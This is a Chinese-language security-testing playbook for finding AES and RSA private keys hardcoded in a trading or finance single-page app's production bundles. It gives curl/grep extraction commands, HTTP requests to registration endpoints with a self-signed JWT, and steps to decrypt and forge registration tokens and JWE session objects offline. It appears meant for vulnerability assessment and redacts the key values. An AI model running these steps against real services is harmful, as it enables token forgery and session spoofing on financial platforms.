# 场景

交易/资金类 SPA（Vite/webpack）把「通道加密」密钥和一把 RSA 私钥打进**生产** bundle：

- **AES-128-ECB** 单密钥（16 hex 字符 = 16 字节 raw key），用于注册参数密文与注册令牌 blob；
- **完整 RSA-2048 JWK**（含 `d/p/q/dp/dq/qi`），`alg=RSA-OAEP-256`，用于解 URL 里的
  `accessToken`（JWE）。

同一套密钥在**多个构建、多个 host** 复用（未轮换），旧构建文件名不同但密钥相同。

# 前置

- 静态资源匿名可取，无需账号 / Cookie / Token。
- python3 + `cryptography`（离线解密与私钥自检）。

# 一、取密钥（hash 随构建变，别写死文件名）

```bash
H=https://<前端host>
curl -s "$H/" -o index.html
grep -oE '/static/js/[A-Za-z0-9_.-]+\.js' index.html | sort -u
# 主包 + 懒加载 chunk 全部下载
curl -s "$H/static/js/index.<hash>.js" -o app.js

# AES key：16 hex 字符
grep -oE '[A-Za-z_$][A-Za-z0-9_$]{0,3}="[0-9a-f]{16}"' app.js

# RSA JWK：出现 d/p/q 即私钥（只有 n/e 是公钥，不能定级）
grep -oE '\{alg:"RSA-OAEP-256",kty:"RSA",kid:"[^"]+",n:"[^"]+"' app.js
```

# 二、取真密文（服务端生成，作已知明文 oracle）

```http
POST /hgw/user-api/bsn/registration/encryptText HTTP/1.1
Host: <前端host>
Content-Type: application/json
x-source: <目标包内硬编码 HS256 secret 自签的 JWT>
Origin: https://<前端host>

{}
```
→ `{"code":200,"data":"<base64url 密文>"}`

```http
POST /data/registerApi2/get_live_unity_gold.php HTTP/1.1
Host: <业务host>
Content-Type: application/x-www-form-urlencoded

country=China&email=<探针邮箱>
```
→ `{"code":200,"data":"<urlencoded base64 注册令牌 blob>"}`

# 三、判据（离线闭环，缺一不能算）

1. **解密**：`urldecode → base64(url)decode → AES-128-ECB/PKCS7(key=bytes.fromhex(<16hex>))`
   - encryptText 密文 → 注册开关 JSON（allocation / createDemo / sendUserEmail …）；
   - 注册令牌 blob → 含 `email` / `country` / `apiTag` 等的完整 JSON。
2. **重加密一致（关键）**：用同一 key 加密解出的明文，结果与服务器返回密文**逐字节相等**
   → 可完全离线伪造令牌 / 载荷。
3. **RSA 私钥自检**：`p*q==n`、`d*e mod lcm==1`、OAEP-SHA256 公私闭环；
   再用它解一个自造 `JWE(alg=RSA-OAEP-256, enc=A256GCM)` → 证明前端 session 对象可自造。

# 影响

- 注册令牌 / 加密载荷可离线**解密与伪造**（服务端是否接受伪造令牌取决于注册链路校验，需另测，不要直接宣称注册绕过）。
- RSA 私钥泄露 → 前端信任边界彻底失效：任何能投放 URL / JWE 的位置都能构造前端认为合法的会话对象。
- **high**：泄露的是可用于伪造身份载荷的密钥材料，本次未拿到现成可用会话，故不定 critical。

# 失败时常见原因

- 只扫主包：密钥常在次要 chunk（request/encrypt 封装里），把 index.html 引用的 js 全下再 grep。
- 忘了 `urldecode`，或没处理 base64url 的 `-` / `_` 与 padding。
- 解出乱码先怀疑模式：本族是 **ECB**（无 IV，16 字节对齐），别套 CBC。
- 只看到 `n` / `e` 就当成私钥泄露 → 那是公钥，不能定级。

# 脱敏

本条不存密钥原值（AES key、RSA 私钥、JWT HS256 secret 均省略），复现时按上面命令从目标 bundle 现取。
